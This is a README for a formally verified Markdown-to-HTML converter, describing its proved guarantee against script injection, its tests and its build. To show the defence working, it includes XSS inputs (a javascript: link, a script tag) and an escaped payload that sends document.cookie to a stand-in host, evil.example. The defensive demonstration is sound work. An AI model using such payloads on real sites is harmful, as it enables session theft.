# rattle-markdown

A Markdown to HTML converter written in [Rattle](https://github.com/anthropics/rattle), with a machine-checked
proof that its HTML can't run a script. You can give it text from anyone, such as a comment box, a forum post
or a chat message, and put what it writes straight into a web page.

```sh
$ printf '# Hi\n\n[click](javascript:alert(1)) <script>alert(1)</script> *ok*\n' | ./markdown
<h1>Hi</h1>
<p><a href="">click</a> &lt;script&gt;alert(1)&lt;/script&gt; <em>ok</em></p>
```

## See it work

[![The 24-second demo film: a post with three attacks goes through the converter and each comes out as plain text, thousands more follow, then the proof result](demo/preview.gif)](demo/rattle-markdown-demo.mp4)

The preview above is silent. The film with its music is [`demo/rattle-markdown-demo.mp4`](demo/rattle-markdown-demo.mp4); GitHub offers it as a download.

![A Markdown post with three attacks in it, beside the HTML that the verified build wrote: the javascript:
link became href="", and the script and img tags became plain text](examples/attack.png)

Its first three lines, exactly as the verified build wrote them, as GitHub shows them:

<h1>Free prize, click below</h1>
<p><a href="">Claim it</a>
&lt;script&gt;fetch(&quot;https://evil.example/?c=&quot; + document.cookie)&lt;/script&gt;</p>

More examples, each with its input, its real output and a picture of both, are in [`examples/`](examples/).

## The safety promise

Every byte that the converter writes comes from this list, and from nothing else:

- **Tags from a fixed list.** `<p>`, `<h1>`–`<h6>`, `<em>`, `<strong>`, `<code>`, `<pre>`, `<blockquote>`, `<ul>`,
  `<ol>`, `<li>`, `<hr />`, `<br />`, `<a>` and `<img>`, and their closing tags. Never `<script>`, `<style>`,
  `<iframe>` or any other tag.
- **Text, escaped.** Each `&`, `<`, `>` and `"` of the reader's text is written as `&amp;`, `&lt;`, `&gt;` or `&quot;`,
  so text can't start a tag or leave an attribute.
- **Only these attributes:** `href` and `title` on links, `src`, `alt` and `title` on images, `class="language-…"`
  on code blocks and `start` on numbered lists. Never `onclick`, `onerror`, `style` or any other. Every value is
  in double quotes and escaped.
- **Only safe links.** A URL is written only if a browser would read it as relative, or with the scheme
  `http:`, `https:` or `mailto:`, in any case. Anything else, such as `javascript:`, `vbscript:`, `data:` or
  `file:`, becomes `href=""`. Bytes outside a short safe set are written as `%` and two hex digits, so the
  browser reads the same scheme that the check saw.

`markdown/specs/Lib.antt` states this as a definition, `Safe`: the output is a list of pieces, each written by
the function `render`. That file is the part to read and review: the proofs only have to convince the
checker, but the definition has to say what you mean.

## What is proved, and what is tested

**Proved by Rattle.** The verified build fails unless every proof checks, and the executable comes out of
that build.

| Property | Where |
|---|---|
| Whatever the program writes to standard output is, at every moment, the start of a `Safe` output; when it exits with 0, it read all its input and the whole output is `Safe` | `main`'s contract in `markdown/src/main.rt`, which is what the verdict states; `markdown/proofs/Guarantee.antt` spells the claim out |
| Every result of `convert` is `Safe` | `convert`'s contract, and the invariant of `Html` in `markdown/src/html.rt` |
| The program never panics: no index out of bounds, no arithmetic overflow | `#![never_panics]` in `main.rt` |
| Converting always ends, for any input | every function of `md.rt` and `html.rt` is `#[total]`; the loops' measures are in `markdown/proofs/Invariants.antt` |
| No undefined behaviour, for any input | the verdict of the executable |
| Text and attribute values can't contain `<`, `>` or `"` | `text_plain`, `href_clean` in `markdown/specs/Facts.antt` |
| A browser decoding a link's `href` finds the same scheme as the check, or none | `href_is_entities`, `safe_url_percent` in `markdown/specs/Facts.antt` |
| In any `Safe` output, every `<` starts an allowed tag | `safe_tags_ok` in `markdown/specs/Tags.antt` |

What the proofs assume: Rattle's trusted base (its proof checker, front end, models of x86 and Linux, and
standard library contracts; see Rattle's `docs/THREAT_MODEL.md`), and that a browser parses HTML as the
standard says. The program can still be stopped by running out of memory, as any program can. Reading
standard input ends when the input does, so a pipe that never closes keeps it waiting.

**Tested only.** These are claims about behaviour that no proof covers.

| Property | How | Result |
|---|---|---|
| The HTML is what CommonMark says | the examples of CommonMark 0.31.2 that use only the supported features (`tests/run_spec.py`) | all 465 pass. Of the 187 out-of-scope examples, 23 happen to pass too |
| No unsafe output, checked a second way | 187 known XSS strings and 5,000 random inputs, checked by an HTML parser against the allowlist (`tests/run_attacks.py`) | 0 unsafe outputs, 0 crashes |
| It stays fast on hostile input | 31 inputs built to be slow, 0.3 to 9 MB each (`tests/pathological.py`) | slowest 0.6 s, for 9 MB of nested lists |

## Supported Markdown

A subset of [CommonMark 0.31.2](https://spec.commonmark.org/0.31.2/):

- Paragraphs, ATX (`#`) and setext (`===`) headings, thematic breaks, indented and fenced code blocks, block
  quotes, bullet and numbered lists (tight and loose), hard and soft line breaks.
- Emphasis and strong emphasis, code spans, backslash escapes, inline links and images with titles, and
  autolinks (`<https://…>`, `<name@example.com>`).

Not supported, on purpose or for now:

- **Raw HTML** is shown as text. That is the point of a safe converter.
- **Link reference definitions** (`[name]: /url`) and **entity references** (`&copy;`) are left as text.
- **Links with other schemes**, such as `irc:` or `ftp:`, get `href=""`.
- It runs on **Linux on x86-64** only, the one target that Rattle proves programs for.
- Block quotes and lists nest at most 16 deep; deeper markers are read as text.
- Some Unicode punctuation is treated as letters when deciding emphasis.
- **Tabs** at the start of a line (among the spaces, `>` and list markers there) become spaces, up to the
  next multiple of 4 columns, before the line is parsed. CommonMark does the same for structure, but keeps a
  tab that turns out to be code. So inside a fenced code block, a line that starts with a tab, or with `>` or
  a list marker and then a tab, loses that tab: a Makefile in a ```` ``` ```` block comes out with spaces.
  Indented code keeps its tabs past the first 4 columns.

## Building

You need Linux on x86-64, a built Rattle compiler and its proved standard library, from Rattle commit
`3237c1496bb7566637d2bacf51c67d8c984d4e56`. Rattle's own build uses Bazel; the scripts in `scripts/` run the
same steps with the `rattle` command line. `TOOLCHAIN` names a folder that holds the compiler as
`bin/rattle` and Rattle's source tree (its `rattle/` folder, after its bootstrap) as `src/rattle`; the
scripts add `logic/` and `rlib/`:

```sh
export TOOLCHAIN=/path/to/rattle-toolchain
# Once, after building the compiler with Rattle's bootstrap.sh (see its README; hours on 4 cores):
scripts/setup-logic.sh      # checks the logic the proofs use (minutes)
scripts/build-library.sh    # compiles the standard library (seconds)
scripts/prove-library.sh    # proves it (about 10 minutes on 4 cores)
```

Then, with the same `TOOLCHAIN`:

```sh
scripts/prove-program.sh markdown markdown out   # proves everything; writes the verified executable out/markdown
scripts/theorem-only.sh markdown markdown out --trial   # lists any goal that isn't proved yet
scripts/build-unproved.sh markdown markdown out/markdown-dev   # a quick build with no proofs
```

To run the tests, get CommonMark 0.31.2's `spec.txt`, then:

```sh
curl -LO https://raw.githubusercontent.com/commonmark/commonmark-spec/0.31.2/spec.txt
python3 tests/spec_examples.py spec.txt tests/spec.json
python3 tests/run_spec.py out/markdown tests/spec.json
python3 tests/run_attacks.py out/markdown 5000   # inputs in tests/attacks/cases.json, made by tests/make_attacks.py
python3 tests/pathological.py out/markdown 300000
```

## Layout

| Path | What it holds |
|---|---|
| `markdown/src/html.rt` | The writer: the only code that adds bytes to the output, with the safety invariant |
| `markdown/src/md.rt` | The parser and renderer, which can only write through the writer |
| `markdown/src/main.rt` | `convert`, and `main`, whose contract is what the verdict claims |
| `markdown/src/cli.rt` | Reading standard input and writing standard output, adapted from Rattle's zlib example |
| `markdown/specs/` | The safety promise (`Lib.antt`), lemmas about it (`Facts.antt`, `Tags.antt`), examples (`Examples.antt`) and the claim about system calls (`Filter.antt`) |
| `markdown/proofs/` | The proofs and the loops' invariants |
| `tests/` | CommonMark's examples, the attack inputs, the safety checker and the speed tests |
| `examples/` | Sample inputs, the HTML the verified build wrote for them, and pictures of both |
| `demo/` | The demo film and the scripts that draw it and the example pictures |
| `scripts/` | The build steps, without Bazel |
| `results/RESULTS.md` | The output of the verified build and of each test run |

## License

Apache-2.0 (see `LICENSE`). `markdown/src/cli.rt`, `markdown/specs/Filter.antt`, `markdown/proofs/Cli.antt`,
`markdown/proofs/Events.antt` and two invariants in `markdown/proofs/Invariants.antt` are adapted from Rattle's
examples (Copyright 2026 Anthropic PBC, Apache-2.0). `NOTICE` lists them, with the notice that goes with
them.
